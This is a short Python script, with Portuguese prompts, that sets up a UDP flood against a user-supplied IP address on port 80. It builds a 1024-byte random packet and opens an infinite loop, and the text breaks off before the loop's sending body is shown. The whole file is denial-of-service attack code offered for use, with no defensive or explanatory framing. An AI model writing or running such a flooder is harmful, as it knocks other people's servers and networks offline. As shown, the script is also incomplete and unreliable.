import socket
import random

ip = input("Digite um ip: ")
port = 80

print("Floodando ip: ", ip)
print("Porta: ", port)

client = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
pacote = random._urandom(1024)

while True:
